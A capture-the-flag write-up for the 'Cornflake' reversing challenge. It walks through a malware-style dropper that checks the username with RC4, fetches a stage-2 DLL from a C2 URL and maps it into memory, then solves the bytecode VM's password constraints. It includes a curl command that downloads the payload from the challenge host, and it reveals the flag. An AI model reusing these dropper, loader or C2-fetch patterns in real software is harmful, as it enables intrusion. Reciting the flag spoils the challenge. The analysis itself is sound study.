# Cornflake

**Category:** Reversing | **Difficulty:** Hard | **Flag:** `srdnlen{r3v_c4N_l0ok_l1K3_mAlw4r3}`

## Overview
Multi-stage malware binary that downloads a second-stage DLL containing a bytecode virtual machine which validates a 34-character password (the flag).

## Solution

### Stage 1: Malware Dropper Analysis

The challenge provides `malware.exe`, a PE32+ Windows executable. Static analysis reveals:

1. **Username validation**: RC4-encrypts the Windows username with key `s3cr3t_k3y_v1`, hex-encodes the result, and compares against `46f5289437bc009c17817e997ae82bfbd065545d`. Decrypting reveals the admin username: `super_powerful_admin`.

2. **C2 communication**: On successful username match, connects to `cornflake.challs.srdnlen.it:8000` via HTTP GET to `/updates/check.php?SessionID=<hash>` using WinINet APIs.

3. **PE loader**: Downloads a DLL and manually maps it into memory (VirtualAlloc, section copying, relocation fixups, import resolution), then calls DllMain.

Downloaded the stage2 DLL:
```bash
curl -A "Mozilla/5.0" "http://cornflake.challs.srdnlen.it:8000/updates/check.php?SessionID=46f5289437bc009c17817e997ae82bfbd065545d" -o stage2.bin
```

### Stage 2: Bytecode VM Reversing

The DLL's `MainThread` reads `password.txt`, creates a `payload` object, and calls `payload::stage2(password)`. The constructor loads 685 bytes of bytecode from RVA 0xC7100.

The VM has 3 registers (A, B, C), a stack, and 19 opcodes including:
- **Self-modifying code**: Opcode 2 adds register A to the next bytecode byte. Used as check gates — when CMP returns 1 (equal), it changes FAIL(5) to NOP(6), allowing execution to continue.
- **Password access**: Three opcodes access password characters via absolute index, PC-relative negative offset, or PC-relative positive offset.
- **Unsigned division**: Opcode 18 uses x86 `div` (unsigned).

### Stage 3: Constraint Extraction & Solving

Symbolic execution through the 685-byte bytecode extracts 17 equality checks. Six are auto-satisfied by the `srdnlen{...}` flag format, leaving 12 effective constraints for 25 unknown characters:

| # | Constraint | Determined |
|---|-----------|-----------|
| 7 | `2*p[8] = 228` | p[8]='r' |
| 5 | `(p[21]-2)^128 = 234` | p[21]='l' |
| 14 | `p[p[22]-48] = 114` | p[22]='1' (digit pointing to p[1]='r') |
| 15 | `p[22]+p[24] = 100` | p[24]='3' |
| 8-13,16-17 | Various multi-variable equations | Under-constrained |

The system has 12 constraints for 25 unknowns — multiple valid solutions exist. Z3 finds any satisfying assignment.

Reference `solve_final.py` for the complete solver.

## Key Takeaways
- Multi-stage malware analysis: RC4 crypto → C2 download → in-memory PE loading → VM reversing
- Self-modifying bytecode as a check gate pattern: `CMP; ADD_A_NEXT; FAIL` → on success, FAIL becomes NOP
- Under-constrained systems in CTF: sometimes any valid solution is accepted
- The challenge is inspired by Mandiant's real CORNFLAKE.V3 backdoor research (UNC5518/UNC5774)
